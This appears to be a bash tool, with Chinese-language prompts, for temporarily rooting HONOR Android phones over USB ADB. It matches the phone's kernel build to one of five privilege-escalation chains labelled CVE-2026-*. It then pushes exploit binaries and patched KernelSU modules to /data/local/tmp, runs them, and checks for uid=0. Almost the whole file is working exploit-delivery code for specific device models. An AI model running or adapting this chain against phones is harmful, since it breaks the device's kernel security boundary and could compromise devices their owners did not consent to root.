#!/usr/bin/env bash
# Direct USB-ADB temporary root for HONOR devices (multi-chain, PC side).
# Runs on a computer and does NOT need Shizuku or the phone app.
set -u

HERE="$(cd "$(dirname "$0")" && pwd)"
PAYLOAD="$HERE/payload"
ADB="${ADB:-adb}"
WORK="/data/local/tmp/cve99491"

REL_61258="6.12.58-android16-6-g142ddad31e60-abogki576095858-4k"
REL_61258_B="6.12.58-android16-6-g3a7ac1674240-abogki541502914-4k"
REL_61238="6.12.38-android16-5-gfde7767f6ef6-abogki481467632-4k"
REL_61281="6.12.81-android16-6-g890797cbdad4-abogki586174351-4k"
REL_510236="5.10.236-android12-9-00006-g71f3aedc8b92-ab14427738"

SERIAL=""
MANAGER=""
CHAIN=""
INITIAL_ARGS=$#

usage() {
  cat <<'EOF'
用法:
  ./usb_root.sh [--serial 设备序列号] [--manager kernelsu|ksunext|sukisu|nova]
                [--chain 99491|98260|53361|143204|43499]

漏洞链（按当前内核自动校验）:
  99491  主链 · 6.12.58 (g142)
  98260  备用 · 6.12.58 (g142/g3a7ac) / 6.12.38 (gfde)
  53361  备用 · 6.12.58 (g142)
  143204 6.12.81 (g890797) / 6.12.58 (g142)
  43499  GhostLock · 5.10.236 (g71 · 荣耀 90)

管理器:
  kernelsu : me.weishu.kernelsu      KernelSU 官方
  ksunext  : com.rifsxd.ksunext      KernelSU Next
  sukisu   : com.sukisu.ultra        SukiSU Ultra
  nova     : com.sukisu.nova         SukiSU Nova

说明:
  - 98260 / 53361 / 43499 只支持 KernelSU 官方管理器。
  - 99491 / 143204 支持所有已安装的 KernelSU 系管理器。
  - 不带参数直接运行会先检测设备，再显示当前内核支持的漏洞链与已安装管理器菜单。
  - 每一步只运行一次；失败或运行过后请完整重启手机，等待至少 5 分钟再试。

已适配机型（按内核）:
  6.12.58 g142  : 荣耀 WIN / MagicPad 3 Pro 13.3 / 荣耀 Magic9（旧固件）
  6.12.58 g3a7ac: MagicPad 3 Pro 13.3 / 荣耀 Magic9 / 荣耀 Magic8 Pro / 荣耀 WIN RT2
  6.12.38 gfde  : MagicPad 3 Pro 13.3 / 荣耀 X70i
  6.12.81 g890797: 荣耀 WIN / MagicPad 3 Pro 13.3 / 荣耀 Magic9 / 荣耀 Magic8 Pro /
                   荣耀 Magic8 Pro Air / 荣耀 WIN RT2
  5.10.236 g71  : 荣耀 90（REA-NX9）
  5.15.194 gd1cdcc（荣耀 90 GT / 荣耀 200 等）暂未收录到 PC 端，请用 APP。
EOF
}

die() {
  echo "错误: $*" >&2
  exit 1
}

while [ $# -gt 0 ]; do
  case "$1" in
    --serial|-s)
      [ $# -ge 2 ] || die "--serial 需要设备序列号"
      SERIAL="$2"
      shift 2
      ;;
    --manager|-m)
      [ $# -ge 2 ] || die "--manager 需要管理器名称"
      MANAGER="$2"
      shift 2
      ;;
    --chain|-c)
      [ $# -ge 2 ] || die "--chain 需要漏洞链编号"
      CHAIN="$2"
      shift 2
      ;;
    --help|-h)
      usage
      exit 0
      ;;
    *)
      die "未知参数: $1（使用 --help 查看用法）"
      ;;
  esac
done

chain_supports_kernel() {
  local c="$1" k="$2"
  case "$c" in
    99491) [ "$k" = "$REL_61258" ] ;;
    98260) [ "$k" = "$REL_61258" ] || [ "$k" = "$REL_61258_B" ] || [ "$k" = "$REL_61238" ] ;;
    53361) [ "$k" = "$REL_61258" ] ;;
    143204) [ "$k" = "$REL_61281" ] || [ "$k" = "$REL_61258" ] ;;
    43499) [ "$k" = "$REL_510236" ] ;;
    *) return 1 ;;
  esac
}

chain_desc() {
  case "$1" in
    99491) echo "主链 · 6.12.58 (g142)" ;;
    98260) echo "备用 · 6.12.58 / 6.12.38" ;;
    53361) echo "备用 · 6.12.58" ;;
    143204) echo "6.12.81 (g890797) / 6.12.58 (g142)" ;;
    43499) echo "GhostLock · 5.10.236 (荣耀 90)" ;;
  esac
}

chain_needs_kernelsu() {
  case "$1" in
    98260|53361|43499) return 0 ;;
    *) return 1 ;;
  esac
}

kernel_models() {
  case "$1" in
    "$REL_61258") echo "荣耀 WIN / MagicPad 3 Pro 13.3 / 荣耀 Magic9（6.12.58 旧固件）" ;;
    "$REL_61258_B") echo "荣耀 MagicPad 3 Pro 13.3 / 荣耀 Magic9 / 荣耀 Magic8 Pro / 荣耀 WIN RT2" ;;
    "$REL_61238") echo "荣耀 MagicPad 3 Pro 13.3 / 荣耀 X70i" ;;
    "$REL_61281") echo "荣耀 WIN / 荣耀 MagicPad 3 Pro 13.3 / 荣耀 Magic9 / 荣耀 Magic8 Pro / 荣耀 Magic8 Pro Air / 荣耀 WIN RT2" ;;
    "$REL_510236") echo "荣耀 90（REA-NX9）" ;;
    *) echo "未收录" ;;
  esac
}

supported_chains_for_kernel() {
  local k="$1" out=""
  for c in 99491 98260 53361 143204 43499; do
    if chain_supports_kernel "$c" "$k"; then
      out="${out}${out:+ }$c"
    fi
  done
  echo "$out"
}

manager_pkg() {
  case "$1" in
    kernelsu) echo "me.weishu.kernelsu" ;;
    ksunext) echo "com.rifsxd.ksunext" ;;
    sukisu) echo "com.sukisu.ultra" ;;
    nova) echo "com.sukisu.nova" ;;
  esac
}

manager_label() {
  case "$1" in
    kernelsu) echo "KernelSU 官方" ;;
    ksunext) echo "KernelSU Next" ;;
    sukisu) echo "SukiSU Ultra" ;;
    nova) echo "SukiSU Nova" ;;
  esac
}

manager_flavor() {
  case "$1" in
    kernelsu) echo "kernelsu" ;;
    ksunext) echo "next" ;;
    sukisu) echo "sukisu" ;;
    nova) echo "nova" ;;
  esac
}

command -v "$ADB" >/dev/null 2>&1 || die "找不到 adb。请安装 Android platform-tools，并把 adb 加入 PATH。"

if [ -z "$SERIAL" ]; then
  all_devices=()
  usb_devices=()
  while IFS=$'\t' read -r serial state rest; do
    state="${state%$'\r'}"
    if [ "$state" = "device" ]; then
      all_devices+=("$serial")
      case "$serial" in
        *:*|*_adb-tls-connect*) ;;
        *) usb_devices+=("$serial") ;;
      esac
    fi
  done < <("$ADB" devices 2>/dev/null)

  if [ "${#usb_devices[@]}" -eq 1 ]; then
    SERIAL="${usb_devices[0]}"
  elif [ "${#all_devices[@]}" -eq 1 ]; then
    SERIAL="${all_devices[0]}"
  else
    echo "未检测到唯一的 USB 调试设备。当前设备列表:" >&2
    "$ADB" devices >&2
    echo "请连接并授权 USB 调试，或用 --serial 指定设备。" >&2
    exit 1
  fi
fi

STATE=$("$ADB" -s "$SERIAL" get-state 2>&1 | tr -d '\r' | head -n 1)
[ "$STATE" = "device" ] || die "ADB 设备 $SERIAL 当前状态为 '$STATE'。请确认 USB 调试已开启并允许调试。"

run_shell() {
  "$ADB" -s "$SERIAL" shell "$1" 2>&1 | tr -d '\r'
}
run_shell_line() {
  run_shell "$1" | head -n 1 | tr -d ' \t'
}

MODEL=$(run_shell_line "getprop ro.product.model")
KERNEL=$(run_shell_line "uname -r")
MODELS="$(kernel_models "$KERNEL")"
SUPPORTED="$(supported_chains_for_kernel "$KERNEL")"

echo "ADB 设备: $SERIAL"
echo "设备型号: $MODEL"
echo "内核版本: $KERNEL"
echo "适配机型: $MODELS"
echo "当前内核支持的漏洞链: ${SUPPORTED:-无}"

INTERACTIVE=0
if [ "$INITIAL_ARGS" -eq 0 ] && [ -t 0 ] && [ -n "$SUPPORTED" ]; then
  INTERACTIVE=1
fi

if [ -z "$CHAIN" ]; then
  if [ -z "$SUPPORTED" ]; then
    die "当前内核 $KERNEL 暂无 PC 端适配的漏洞链（已适配机型见 --help）。"
  fi
  if [ "$INTERACTIVE" = "1" ]; then
    echo
    echo "荣耀临时 root 工具 · USB 调试电脑版"
    echo "=============================================="
    echo "当前内核 $KERNEL"
    echo "适配机型: $MODELS"
    echo
    idx=0
    default_choice=""
    for c in 99491 98260 53361 143204 43499; do
      idx=$((idx + 1))
      if chain_supports_kernel "$c" "$KERNEL"; then
        mark="支持"
        [ -z "$default_choice" ] && default_choice="$idx"
      else
        mark="当前内核不支持"
      fi
      printf '  %d. CVE-2026-%-6s %-40s [%s]\n' "$idx" "$c" "$(chain_desc "$c")" "$mark"
    done
    echo
    read -r -p "请选择漏洞链 [1-5，默认 $default_choice]: " choice || true
    choice="${choice:-$default_choice}"
    case "$choice" in
      1|99491|cve99491) CHAIN="99491" ;;
      2|98260|cve98260) CHAIN="98260" ;;
      3|53361|cve53361) CHAIN="53361" ;;
      4|143204|cve143204) CHAIN="143204" ;;
      5|43499|cve43499) CHAIN="43499" ;;
      *) die "无效选择: $choice" ;;
    esac
  else
    CHAIN="${SUPPORTED%% *}"
  fi
fi

case "$CHAIN" in
  99491|cve99491) CHAIN="99491" ;;
  98260|cve98260) CHAIN="98260" ;;
  53361|cve53361) CHAIN="53361" ;;
  143204|cve143204) CHAIN="143204" ;;
  43499|cve43499) CHAIN="43499" ;;
  *) die "不支持的漏洞链: $CHAIN（可用: 99491, 98260, 53361, 143204, 43499）" ;;
esac

if ! chain_supports_kernel "$CHAIN" "$KERNEL"; then
  die "CVE-2026-$CHAIN 不支持当前内核 $KERNEL；当前内核支持的链: ${SUPPORTED:-无}。请换用支持的漏洞链或重启选择其他机型。"
fi

if [ -n "$MANAGER" ]; then
  case "$MANAGER" in
    kernelsu|ksunext|sukisu|nova) ;;
    *) die "不支持的管理器: $MANAGER（可用: kernelsu, ksunext, sukisu, nova）" ;;
  esac
fi

if chain_needs_kernelsu "$CHAIN"; then
  if [ -n "$MANAGER" ] && [ "$MANAGER" != "kernelsu" ]; then
    die "CVE-2026-$CHAIN 仅支持 KernelSU 官方管理器（kernelsu）。"
  fi
  MANAGER="kernelsu"
elif [ -z "$MANAGER" ]; then
  if [ "$INTERACTIVE" = "1" ]; then
    echo
    echo "选择管理器（当前漏洞链支持所有 KernelSU 系管理器）:"
    idx=0
    installed_first=""
    for m in kernelsu ksunext sukisu nova; do
      idx=$((idx + 1))
      mp=$(manager_pkg "$m")
      if [ -n "$(run_shell "pm path $mp 2>/dev/null" | head -n 1)" ]; then
        mark="已安装"
        [ -z "$installed_first" ] && installed_first="$idx"
      else
        mark="未安装"
      fi
      printf '  %d. %-18s %s [%s]\n' "$idx" "$(manager_label "$m")" "$mp" "$mark"
    done
    default_m="${installed_first:-1}"
    read -r -p "请选择管理器 [1-4，默认 $default_m]: " mchoice || true
    mchoice="${mchoice:-$default_m}"
    case "$mchoice" in
      1|kernelsu) MANAGER="kernelsu" ;;
      2|ksunext) MANAGER="ksunext" ;;
      3|sukisu) MANAGER="sukisu" ;;
      4|nova) MANAGER="nova" ;;
      *) die "无效管理器选择: $mchoice" ;;
    esac
  else
    MANAGER="kernelsu"
  fi
fi

PKG="$(manager_pkg "$MANAGER")"
FLAVOR="$(manager_flavor "$MANAGER")"
LABEL="$(manager_label "$MANAGER")"

PKG_PATH=$(run_shell "pm path $PKG 2>/dev/null" | sed -n 's/^package://p' | head -n 1)
[ -n "$PKG_PATH" ] || die "手机上未安装所选管理器 $LABEL ($PKG)。请先安装，或换用 --manager kernelsu。"

echo
echo "已选择: CVE-2026-$CHAIN（$(chain_desc "$CHAIN")）"
echo "管理器: $LABEL ($PKG)"
if chain_needs_kernelsu "$CHAIN"; then
  echo "管理器限制: 此漏洞链仅支持 KernelSU 官方管理器。"
else
  echo "管理器限制: 支持 KernelSU 系管理器；需先在手机上安装。"
fi

MODS=$(run_shell "grep '^kernelsu ' /proc/modules 2>/dev/null")
if [ -n "$MODS" ]; then
  echo "检测到 KernelSU 内核模块已加载。"
  echo "如果手机弹出 KernelSU 授权，请允许。"
  SU=$(run_shell "su -c id 2>&1")
  echo "$SU"
  case "$SU" in
    *"uid=0"*)
      echo "当前已经是临时 root（本次开机有效），不需要重复执行。"
      exit 0
      ;;
  esac
  die "KernelSU 模块已加载但 su 不可用，请重启手机后再试。"
fi

BOOT_ID=$(run_shell_line "cat /proc/sys/kernel/random/boot_id 2>/dev/null")
PARKED=$(run_shell_line "cat $WORK/PARKED 2>/dev/null")
if [ -n "$BOOT_ID" ] && [ "$BOOT_ID" = "$PARKED" ]; then
  die "当前开机周期存在 PARKED 标记。必须完整重启手机并等待至少 5 分钟后再试。"
fi
if [ "$CHAIN" = "98260" ]; then
  PARKED2=$(run_shell_line "cat /data/local/tmp/cve98260/PARKED 2>/dev/null")
  if [ -n "$BOOT_ID" ] && [ "$BOOT_ID" = "$PARKED2" ]; then
    die "98260 在当前开机周期留下了 PARKED 标记。必须完整重启手机后再试。"
  fi
fi
if [ "$CHAIN" = "143204" ]; then
  P143=$(run_shell_line "cat /data/local/tmp/cve143204/exp.bootid 2>/dev/null")
  if [ -n "$BOOT_ID" ] && [ "$BOOT_ID" = "$P143" ]; then
    die "143204 在当前开机周期已经运行过。必须完整重启手机后再试。"
  fi
fi
RAN=$(run_shell_line "cat $WORK/exp.bootid 2>/dev/null")
if [ -n "$BOOT_ID" ] && [ "$BOOT_ID" = "$RAN" ]; then
  die "本次开机已经运行过一次提权。请重启手机并等待至少 5 分钟后再试。"
fi

UP=$(run_shell_line "cut -d. -f1 /proc/uptime 2>/dev/null")
if [[ "$UP" =~ ^[0-9]+$ ]]; then
  echo "已开机: $UP 秒"
  if [ "$UP" -lt 300 ]; then
    REMAIN=$((300 - UP))
    echo "开机不足 5 分钟，等待 $REMAIN 秒后自动继续（Ctrl+C 可取消）..."
    while [ "$REMAIN" -gt 0 ]; do
      printf '\r等待中... %s 秒' "$REMAIN"
      sleep 1
      REMAIN=$((REMAIN - 1))
    done
    printf '\n'
  fi
else
  echo "[!] 未读取到开机时间，继续执行。"
fi
if [[ "$UP" =~ ^[0-9]+$ ]] && [ "$UP" -gt 900 ]; then
  die "本次开机已经运行 $UP 秒，超过 15 分钟。请重启手机，开机后等待至少 5 分钟并在 15 分钟内再试。"
fi

write_marker() {
  if [ -n "$BOOT_ID" ]; then
    run_shell "mkdir -p $WORK && printf '%s\\n' '$BOOT_ID' > $WORK/exp.bootid 2>&1" >/dev/null
  fi
}

echo
echo "部署 CVE-2026-$CHAIN payload ..."

case "$CHAIN" in
  99491)
    TARGET="$WORK"
    BASE_FILES=(exp ksud kernelsu.ko profile.json extract_manager.sh)
    SYMS="ko-syms-$REL_61258.txt"
    for f in "${BASE_FILES[@]}" "$SYMS"; do
      [ -f "$PAYLOAD/$f" ] || die "payload 缺少 $f。请完整解压本文件夹。"
    done
    run_shell "mkdir -p $TARGET; rm -rf $TARGET/cache; rm -f $TARGET/exp $TARGET/kernelsu.ko $TARGET/ksud $TARGET/profile.json $TARGET/extract_manager.sh $TARGET/$SYMS $TARGET/ksu-patched.ko $TARGET/ksu-patched2.ko" >/dev/null
    for f in "${BASE_FILES[@]}" "$SYMS"; do
      echo "  push $f"
      "$ADB" -s "$SERIAL" push "$PAYLOAD/$f" "$TARGET/$f" >/dev/null || die "adb push 失败: $f"
    done
    run_shell "chmod 755 $TARGET/exp $TARGET/ksud" >/dev/null
    if [ "$MANAGER" = "kernelsu" ]; then
      KSUD="$TARGET/ksud"
      KO="$TARGET/kernelsu.ko"
      echo "使用内置 KernelSU 官方 ksud/LKM。"
    else
      echo "从管理器安装包中提取 ksud/LKM..."
      EX=$(run_shell "sh $TARGET/extract_manager.sh $PKG $TARGET 2>&1")
      echo "$EX"
      case "$EX" in
        *MGR_OK*) ;;
        *) die "管理器载荷提取失败。请确认管理器已安装，或改用 --manager kernelsu。" ;;
      esac
      KSUD="$TARGET/cache/ksud"
      KO="$TARGET/cache/kernelsu.ko"
    fi
    CMD="cd $TARGET && CVE99491_KSUD=$KSUD CVE99491_KO=$KO CVE99491_KSU_MANAGER=$PKG CVE99491_FLAVOR=$FLAVOR ./exp --mode=tracefs --ksu --profile ./profile.json --workdir $TARGET --pm-backend=pm --syms ./$SYMS 2>&1"
    ;;
  98260)
    TARGET="/data/local/tmp/cve98260"
    BASE_FILES=(run.sh root_stage.sh magicroot libmagicroot.so clean.sh)
    SYMS="ko-syms-$KERNEL.txt"
    for f in "${BASE_FILES[@]}" "$SYMS"; do
      [ -f "$PAYLOAD/cve98260/$f" ] || die "payload 缺少 cve98260/$f。请完整解压本文件夹。"
    done
    run_shell "mkdir -p $TARGET; rm -rf $TARGET/cache; rm -f $TARGET/*" >/dev/null
    for f in "${BASE_FILES[@]}" "$SYMS"; do
      echo "  push $f"
      "$ADB" -s "$SERIAL" push "$PAYLOAD/cve98260/$f" "$TARGET/$f" >/dev/null || die "adb push 失败: $f"
    done
    run_shell "chmod 755 $TARGET/magicroot $TARGET/libmagicroot.so $TARGET/run.sh $TARGET/root_stage.sh" >/dev/null
    write_marker
    CMD="cd $TARGET && sh run.sh 2>&1"
    ;;
  53361)
    TARGET="/data/local/tmp/pc53361"
    BASE_FILES=(cve53361 ksu_chain.sh cve53361-post.sh hb-manager.ko ko_patch ksud-cleanroom syms_kernel.txt run_53361.sh)
    for f in "${BASE_FILES[@]}"; do
      [ -f "$PAYLOAD/cve53361/$f" ] || die "payload 缺少 cve53361/$f。请完整解压本文件夹。"
    done
    run_shell "mkdir -p $TARGET; rm -f $TARGET/*" >/dev/null
    for f in "${BASE_FILES[@]}"; do
      echo "  push $f"
      "$ADB" -s "$SERIAL" push "$PAYLOAD/cve53361/$f" "$TARGET/$f" >/dev/null || die "adb push 失败: $f"
    done
    run_shell "chmod 755 $TARGET/cve53361 $TARGET/ksu_chain.sh $TARGET/cve53361-post.sh $TARGET/ksud-cleanroom $TARGET/ko_patch $TARGET/run_53361.sh" >/dev/null
    write_marker
    CMD="CVE53361_SRC=$TARGET CVE53361_MANAGER_PKG=me.weishu.kernelsu sh $TARGET/run_53361.sh 2>&1"
    ;;
  143204)
    TARGET="/data/local/tmp/cve143204"
    case "$KERNEL" in
      "$REL_61281")
        PROFILE="profile-aap-6.12.81.json"
        KSYMS="ksyms_raw-aap-6.12.81.txt"
        ;;
      "$REL_61258")
        PROFILE="profile-g142-6.12.58.json"
        KSYMS="ksyms_raw-g142-6.12.58.txt"
        ;;
      *)
        die "143204 未适配当前内核: $KERNEL"
        ;;
    esac
    for f in uar "$PROFILE" "$KSYMS"; do
      [ -f "$PAYLOAD/cve143204/$f" ] || die "payload 缺少 cve143204/$f。请完整解压本文件夹。"
    done
    run_shell "mkdir -p $TARGET; rm -rf $TARGET/cache; rm -f $TARGET/uar $TARGET/run.log $TARGET/$PROFILE $TARGET/$KSYMS" >/dev/null
    for f in uar "$PROFILE" "$KSYMS"; do
      echo "  push $f"
      "$ADB" -s "$SERIAL" push "$PAYLOAD/cve143204/$f" "$TARGET/$f" >/dev/null || die "adb push 失败: $f"
    done
    run_shell "chmod 755 $TARGET/uar" >/dev/null
    CP=$(run_shell "cp $TARGET/$KSYMS /data/local/tmp/ksyms_raw.txt 2>&1")
    case "$CP" in
      *"Permission denied"*|*__ERR__*) die "准备 ksyms 失败: $CP" ;;
    esac
    write_marker
    if [ -n "$BOOT_ID" ]; then
      run_shell "printf '%s\\n' '$BOOT_ID' > $TARGET/exp.bootid 2>&1" >/dev/null
    fi
    echo "  profile=$PROFILE manager=$LABEL"
    ;;
  43499)
    TARGET="/data/local/tmp/cve43499"
    BASE_FILES=(setup.sh ksu_loader.tmpl ksu_rules kernelsu.ko load_ko magiskpolicy ksud kmsg_dumper manifest LICENSE README.txt)
    for f in "${BASE_FILES[@]}"; do
      [ -f "$PAYLOAD/cve43499/$f" ] || die "payload 缺少 cve43499/$f。请完整解压本文件夹。"
    done
    [ -f "$PAYLOAD/cve43499/exploits/9.0.0.211/exploit" ] || die "payload 缺少 cve43499/exploits/9.0.0.211/exploit。"
    run_shell "mkdir -p $TARGET/exploits/9.0.0.211; rm -f $TARGET/*.sh $TARGET/*.tmpl $TARGET/ksu_rules $TARGET/kernelsu.ko $TARGET/load_ko $TARGET/magiskpolicy $TARGET/ksud $TARGET/kmsg_dumper $TARGET/manifest $TARGET/LICENSE $TARGET/README.txt $TARGET/exploits/9.0.0.211/exploit" >/dev/null
    for f in "${BASE_FILES[@]}"; do
      echo "  push $f"
      "$ADB" -s "$SERIAL" push "$PAYLOAD/cve43499/$f" "$TARGET/$f" >/dev/null || die "adb push 失败: $f"
    done
    echo "  push exploits/9.0.0.211/exploit"
    "$ADB" -s "$SERIAL" push "$PAYLOAD/cve43499/exploits/9.0.0.211/exploit" "$TARGET/exploits/9.0.0.211/exploit" >/dev/null || die "adb push 失败: exploit"
    run_shell "chmod 755 $TARGET/setup.sh $TARGET/exploits/9.0.0.211/exploit $TARGET/load_ko $TARGET/magiskpolicy $TARGET/ksud $TARGET/kmsg_dumper" >/dev/null
    write_marker
    CMD="cd $TARGET && sh setup.sh 2>&1"
    ;;
esac

echo
if [ "$CHAIN" = "143204" ]; then
  echo "开始执行 CVE-2026-143204 提权（后台运行并监视日志，通常 1-5 分钟）..."
  echo "请保持手机亮屏，不要触摸屏幕、不要切换应用。"
  run_shell "cd $TARGET && rm -f run.log && (UAR_MANAGER=$PKG nohup ./uar --profile ./$PROFILE < /dev/null > run.log 2>&1 &)" >/dev/null
  START_TS=$(date +%s)
  DEADLINE=$((START_TS + 420))
  OUT=""
  while [ "$(date +%s)" -lt "$DEADLINE" ]; do
    sleep 2
    OUT=$(run_shell "cat $TARGET/run.log 2>/dev/null")
    case "$OUT" in
      *"LATE_LOAD_END live="*|*VIEW_FAIL*|*GATE_FAIL*|*WRITE_FAIL*|*VERIFY_FAIL*|*LEAK_FAIL*|*CRED_LEAK_FAIL*|*SELECT_FAIL*) break ;;
    esac
  done
  echo "$OUT"
  if [ -z "$OUT" ]; then
    echo "[-] 未读取到 143204 日志（可能仍在运行）"
  fi
elif [ "$CHAIN" = "43499" ]; then
  echo "开始执行 CVE-2026-43499 GhostLock（荣耀 90 / 5.10.236），通常 1-5 分钟..."
  echo "请保持手机亮屏，不要触摸屏幕、不要切换应用。"
  "$ADB" -s "$SERIAL" shell "$CMD" 2>&1
else
  echo "开始执行 CVE-2026-$CHAIN 提权，通常需要 1-3 分钟。"
  echo "请保持手机亮屏，不要触摸屏幕、不要切换应用。"
  "$ADB" -s "$SERIAL" shell "$CMD" 2>&1
fi

echo
echo "检查 root 是否生效..."
echo "如果手机弹出 KernelSU 授权，请允许。"
SU=$(run_shell "su -c id 2>&1")
echo "$SU"
case "$SU" in
  *"uid=0"*)
    echo "临时 ROOT 成功（仅本次开机有效，重启后失效）。"
    echo "漏洞链: CVE-2026-$CHAIN"
    echo "机型: $MODEL / $MODELS"
    echo "管理器: $LABEL ($PKG)"
    echo "请打开 $LABEL 管理器，确认状态显示“工作中”。"
    exit 0
    ;;
  *)
    echo "临时 ROOT 失败。请重启手机并等待至少 5 分钟后再试；不要在同一开机周期重复运行。" >&2
    exit 1
    ;;
esac
